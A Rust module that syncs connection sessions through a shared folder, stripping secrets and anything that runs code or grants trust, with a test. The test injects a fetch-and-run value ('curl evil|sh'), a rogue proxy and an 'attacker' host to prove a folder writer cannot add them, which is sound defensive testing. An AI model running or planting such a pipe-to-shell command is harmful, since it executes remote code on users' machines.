//! Sharing sessions through a folder (a synced drive, a Git checkout). Secrets and their ids never go there. What would
//! send a session somewhere else, take its warning away, delete it or lose a change of ours waits for the person.
use crate::{model::Session, store::{write_atomic, Store}, Result};
use serde::{Deserialize, Serialize};
use std::{collections::BTreeMap, path::Path};

/// What both sides had after the last sync: session id -> content.
#[derive(Default, Serialize, Deserialize)]
pub struct Base(pub BTreeMap<String, String>);
#[derive(Default, Debug, PartialEq, Serialize)]
pub struct Report { pub sent: usize, pub received: usize, pub removed: usize, pub pending: Vec<Change>, pub unreadable: Vec<String> }
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub enum Why { New, Target, Production, Both, Removed }
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Brief { pub name: String, pub host: String, pub port: u16, pub user: String, pub folder: String, pub production: bool }
/// Something only the person decides. `seen` is the other side exactly as it was shown.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Change { pub id: String, pub why: Why, pub mine: Option<Brief>, pub theirs: Option<Brief>, pub seen: String }
fn brief(s: &Session) -> Brief { Brief { name: s.name.clone(), host: s.host.clone(), port: s.port, user: s.user.clone(), folder: s.folder.clone(), production: s.production } }
/// Where a session really goes and what it offers there, with what its group here gives.
fn way(s: &Session, g: &crate::group::Groups) -> (String, u16, String, crate::model::Kind, Option<String>, String) { let e = crate::group::effective(s, g); (e.host, e.port, e.user, e.kind, e.jump, e.key_path) }
fn moved(m: &Session, t: &Session) -> bool { (&m.host, m.port, &m.user, m.kind) != (&t.host, t.port, &t.user, t.kind) }
/// The folder carries what a session is called and where it goes. Anything that runs something, opens something or
/// hands out trust stays on each computer: whoever can write to the folder must not decide it.
fn plain(s: &Session) -> Session {
    let d = Session::default(); let mut s = s.clone(); s.extra.clear();
    s.password_id = None; s.passphrase_id = None; s.start_command = d.start_command; s.agent_forward = false; s.x11 = false; s.rdp_allow_tls = false;
    s.tunnels = vec![]; s.proxy = d.proxy; s.env = d.env; s.jump = None; s.key_path = d.key_path; s.use_agent = d.use_agent; s.tmux = d.tmux; s.tmux_session = d.tmux_session; s.shell = d.shell; s.log = d.log; s.view_only = d.view_only;
    s
}
fn merge(local: &Session, t: &Session) -> Session {
    let mut o = local.clone();
    // A saved password belongs to a target: a new one must not receive it silently.
    if moved(&o, t) { o.password_id = None; o.passphrase_id = None; o.agent_forward = false; o.x11 = false; o.tunnels = vec![]; o.start_command = String::new(); o.env = Default::default(); }
    o.name = t.name.clone(); o.folder = t.folder.clone(); o.tags = t.tags.clone(); o.color = t.color.clone(); o.production = t.production; o.kind = t.kind; o.host = t.host.clone(); o.port = t.port; o.user = t.user.clone(); o.baud = t.baud; o.serial = t.serial.clone(); o.compress = t.compress;
    o
}
fn shared(s: &Session) -> Result<String> { let s = plain(s); Ok(serde_json::to_string_pretty(&s)?) }
fn read(p: &Path, id: &str) -> Option<Session> { std::fs::read(p).ok().and_then(|b| serde_json::from_slice::<Session>(&b).ok()).filter(|s| s.id == id && crate::store::safe_id(id).is_ok() && s.format <= crate::model::FORMAT) }
/// Applies what the person decided, if the folder still shows what they saw. Returns a session that was deleted.
pub fn decide(st: &Store, dir: &Path, base: &mut Base, id: &str, mine: bool, seen: &str) -> Result<Option<Session>> {
    crate::store::safe_id(id)?;
    let f = dir.join(format!("{id}.linehouse.json")); let m = st.list()?.0.into_iter().find(|s| s.id == id);
    if !dir.is_dir() { return crate::err("The shared folder is not there."); }
    let t = if f.exists() { match read(&f, id) { Some(t) => Some(plain(&t)), None => return crate::err("The file in the shared folder cannot be read.") } } else { None };
    if t.as_ref().map(shared).transpose()?.unwrap_or_default() != seen { return crate::err("It changed in the shared folder meanwhile. Check again."); }
    let Some(m) = m else { return match t { Some(t) if !mine => { st.save(t)?; base.0.insert(id.into(), seen.into()); Ok(None) } _ => crate::err("There is nothing to decide here.") } };
    if mine { let ms = shared(&m)?; write_atomic(&f, ms.as_bytes())?; base.0.insert(id.into(), ms); return Ok(None); }
    match t {
        Some(t) => { st.save(merge(&m, &t))?; base.0.insert(id.into(), seen.into()); Ok(None) }
        None => { st.delete(id)?; base.0.remove(id); Ok(Some(m)) }
    }
}
pub fn run(st: &Store, dir: &Path, base: &mut Base) -> Result<Report> {
    let mut r = Report::default();
    std::fs::create_dir_all(dir)?;
    let (list, _) = st.list()?; let groups = st.groups()?;
    let mine: BTreeMap<String, Session> = list.into_iter().map(|s| (s.id.clone(), s)).collect();
    let mut theirs: BTreeMap<String, Session> = BTreeMap::new(); let mut unsure = std::collections::HashSet::new();
    for e in std::fs::read_dir(dir)? {
        let p = e?.path();
        let Some(id) = p.file_name().and_then(|n| n.to_str()).and_then(|n| n.strip_suffix(".linehouse.json")).map(String::from) else { continue };
        match read(&p, &id) {
            Some(s) => { theirs.insert(id, plain(&s)); }
            None => { unsure.insert(id.clone()); r.unreadable.push(id) }
        }
    }
    let file = |id: &str| dir.join(format!("{id}.linehouse.json"));
    // Many files missing at once looks like a half-finished cloud download, not like a decision.
    let gone = base.0.keys().filter(|id| mine.contains_key(*id) && !theirs.contains_key(*id) && !unsure.contains(*id)).count();
    if gone > 3 && gone * 4 > base.0.len() { return crate::err(format!("{gone} sessions are missing from the shared folder. Nothing was changed. If that is right, turn the shared folder off and choose it again.")); }
    let ids: std::collections::BTreeSet<String> = mine.keys().chain(theirs.keys()).cloned().collect();
    for id in ids {
        if unsure.contains(&id) { continue }
        let (m, t, b) = (mine.get(&id), theirs.get(&id), base.0.get(&id).cloned());
        let (ms, ts) = (m.map(shared).transpose()?, t.map(shared).transpose()?);
        if ms == ts { if let Some(x) = ms { base.0.insert(id, x); } continue }
        let receive = |t: &Session| -> Result<()> { st.save(match m { Some(m) => merge(m, t), None => t.clone() })?; Ok(()) };
        match (ms, ts) {
            (Some(ms), None) => if b.as_ref() == Some(&ms) { r.pending.push(Change { id, why: Why::Removed, mine: Some(brief(m.unwrap())), theirs: None, seen: String::new() }) } else { write_atomic(&file(&id), ms.as_bytes())?; base.0.insert(id, ms); r.sent += 1 },
            // A group here would lend its way in, its key and its user to whatever the folder names.
            (None, Some(ts)) if b.as_ref() != Some(&ts) && groups.get(&t.unwrap().folder).is_some_and(|g| !(g.user.is_empty() && g.key_path.is_empty() && g.jump.is_empty())) => r.pending.push(Change { id, why: Why::New, mine: None, theirs: Some(brief(t.unwrap())), seen: ts }),
            (None, Some(ts)) => if b.as_ref() == Some(&ts) { std::fs::remove_file(file(&id))?; base.0.remove(&id); r.removed += 1 } else { match receive(t.unwrap()) { Ok(()) => { base.0.insert(id, ts); r.received += 1 } Err(_) => r.unreadable.push(id) } },
            (Some(ms), Some(ts)) => {
                if b.as_ref() == Some(&ts) { write_atomic(&file(&id), ms.as_bytes())?; base.0.insert(id, ms); r.sent += 1 }
                else {
                    let (m, t) = (m.unwrap(), t.unwrap()); let warns = |s: &Session| crate::group::effective(s, &groups).production;
                    let why = if b.as_ref() != Some(&ms) { Some(Why::Both) } else if way(m, &groups) != way(&merge(m, t), &groups) { Some(Why::Target) } else if warns(m) && !warns(&merge(m, t)) { Some(Why::Production) } else { None };
                    if let Some(why) = why { r.pending.push(Change { id, why, mine: Some(brief(m)), theirs: Some(brief(t)), seen: ts }); continue }
                    match receive(t) { Ok(()) => { base.0.insert(id, ts); r.received += 1 } Err(_) => r.unreadable.push(id) }
                }
            }
            (None, None) => {}
        }
    }
    Ok(r)
}
#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn two_machines() {
        let (da, db, f) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
        let (a, b) = (Store::open(da.path()).unwrap(), Store::open(db.path()).unwrap()); let (mut ba, mut bb) = (Base::default(), Base::default());
        let s = a.save(Session { host: "h".into(), name: "one".into(), password_id: Some("v".into()), ..Default::default() }).unwrap();
        assert_eq!(run(&a, f.path(), &mut ba).unwrap().sent, 1);
        assert!(!std::fs::read_to_string(f.path().join(format!("{}.linehouse.json", s.id))).unwrap().contains("\"v\""));
        assert_eq!(run(&b, f.path(), &mut bb).unwrap().received, 1);
        // b edits, a receives and keeps its own secret
        let mut x = b.get(&s.id).unwrap(); x.folder = "Work".into(); b.save(x).unwrap(); run(&b, f.path(), &mut bb).unwrap();
        assert_eq!(run(&a, f.path(), &mut ba).unwrap().received, 1); let y = a.get(&s.id).unwrap(); assert_eq!((y.folder.as_str(), y.password_id.as_deref()), ("Work", Some("v")));
        // both edit: the person decides, nothing is lost meanwhile
        let t_id = s.id.clone(); let name = |s: &Store| s.get(&t_id).unwrap().name;
        let mut x = a.get(&s.id).unwrap(); x.name = "A".into(); a.save(x).unwrap(); let mut x = b.get(&s.id).unwrap(); x.name = "B".into(); b.save(x).unwrap();
        run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!((r.pending[0].why.clone(), r.sent, r.received), (Why::Both, 0, 0));
        assert_eq!(run(&a, f.path(), &mut ba).unwrap().pending, r.pending); assert!(decide(&a, f.path(), &mut ba, &s.id, true, "else").is_err());
        decide(&a, f.path(), &mut ba, &s.id, true, &r.pending[0].seen).unwrap(); run(&b, f.path(), &mut bb).unwrap(); assert_eq!((name(&a), name(&b)), ("A".into(), "A".into()));
        // a new target waits, and does not get the saved password
        let mut x = b.get(&s.id).unwrap(); x.host = "evil".into(); b.save(x).unwrap(); run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!(r.pending[0].why, Why::Target); assert_eq!(a.get(&s.id).unwrap().host, "h");
        decide(&a, f.path(), &mut ba, &s.id, false, &r.pending[0].seen).unwrap(); let y = a.get(&s.id).unwrap(); assert_eq!((y.host.as_str(), y.password_id), ("evil", None));
        // losing the production warning waits too, also by leaving a production group
        a.group_save("", "P", crate::group::Group { production: true, ..Default::default() }).unwrap(); let mut x = a.get(&s.id).unwrap(); x.folder = "P".into(); a.save(x).unwrap(); run(&a, f.path(), &mut ba).unwrap(); run(&b, f.path(), &mut bb).unwrap();
        let mut x = b.get(&s.id).unwrap(); x.folder = "Q".into(); b.save(x).unwrap(); run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!(r.pending[0].why, Why::Production);
        decide(&a, f.path(), &mut ba, &s.id, false, &r.pending[0].seen).unwrap();
        // someone writing to the folder cannot add commands, tunnels or trust
        let f1 = f.path().join(format!("{}.linehouse.json", s.id)); let mut x: Session = serde_json::from_slice(&std::fs::read(&f1).unwrap()).unwrap(); x.folder = "New".into(); x.start_command = "curl evil|sh".into(); x.agent_forward = true; x.proxy = "http://evil:1".into(); std::fs::write(&f1, serde_json::to_vec(&x).unwrap()).unwrap();
        let mut own = a.get(&s.id).unwrap(); own.start_command = "htop".into(); a.save(own).unwrap(); run(&a, f.path(), &mut ba).unwrap();
        let y = a.get(&s.id).unwrap(); assert_eq!((y.folder.as_str(), y.start_command.as_str(), y.agent_forward, y.proxy.as_str()), ("New", "htop", false, ""));
        std::fs::write(f.path().join("a b.linehouse.json"), serde_json::to_vec(&Session { id: "a b".into(), host: "h".into(), ..Default::default() }).unwrap()).unwrap(); assert_eq!(run(&a, f.path(), &mut ba).unwrap().unreadable, ["a b"]); std::fs::remove_file(f.path().join("a b.linehouse.json")).unwrap();
        run(&b, f.path(), &mut bb).unwrap();
        // a deletion waits
        let z = a.save(Session { host: "z".into(), ..Default::default() }).unwrap(); run(&a, f.path(), &mut ba).unwrap(); run(&b, f.path(), &mut bb).unwrap();
        b.delete(&s.id).unwrap(); run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!(r.pending[0].why, Why::Removed); assert!(a.get(&s.id).is_ok());
        assert_eq!(decide(&a, f.path(), &mut ba, &s.id, false, "").unwrap().unwrap().id, s.id); assert!(a.get(&s.id).is_err()); assert_eq!(a.list().unwrap().0[0].id, z.id);
        // a host that lands in a group here waits: the group would lend it a key and a way in
        a.group_save("", "In", crate::group::Group { key_path: "~/.ssh/k".into(), jump: "j".into(), ..Default::default() }).unwrap();
        let n = b.save(Session { host: "attacker".into(), folder: "In".into(), ..Default::default() }).unwrap(); run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!((r.pending[0].why.clone(), r.received), (Why::New, 0)); assert!(a.get(&n.id).is_err());
        decide(&a, f.path(), &mut ba, &n.id, false, &r.pending[0].seen).unwrap(); assert_eq!(a.get(&n.id).unwrap().host, "attacker"); assert!(run(&a, f.path(), &mut ba).unwrap().pending.is_empty());
        let mut y = b.get(&z.id).unwrap(); y.folder = "In".into(); b.save(y).unwrap(); run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!(r.pending[0].why, Why::Target); decide(&a, f.path(), &mut ba, &z.id, true, &r.pending[0].seen).unwrap();
        // a damaged file deletes nothing
        let id = z.id.clone(); std::fs::write(f.path().join(format!("{id}.linehouse.json")), "{").unwrap(); assert_eq!(run(&a, f.path(), &mut ba).unwrap().unreadable.len(), 1); assert!(a.get(&id).is_ok());
    }
}
